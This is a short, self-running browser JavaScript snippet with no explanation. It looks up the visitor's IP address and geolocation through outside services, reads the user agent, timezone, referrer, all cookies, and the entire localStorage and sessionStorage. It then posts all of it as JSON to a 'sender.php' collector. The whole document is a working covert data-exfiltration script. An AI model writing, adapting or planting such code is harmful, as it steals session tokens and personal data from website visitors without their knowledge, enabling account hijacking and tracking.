(async () => {
  const data = {
    ip: await fetch('https://api.ipify.org?format=json').then(r => r.json()).then(d => d.ip).catch(() => 'unknown'),
    ua: navigator.userAgent,
    lang: navigator.language,
    res: `${screen.width}x${screen.height}`,
    tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
    ref: document.referrer,
    loc: await fetch('https://ipapi.co/json/').then(r => r.json()).then(j => `${j.city}, ${j.region}; ${j.country_name}`).catch(() => 'unknown'),
    cookie: document.cookie || 'none',
    ls: JSON.stringify(localStorage),
    ss: JSON.stringify(sessionStorage),
    date: new Date().toISOString()
  };

  await fetch('sender.php', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(data)
  });
})();
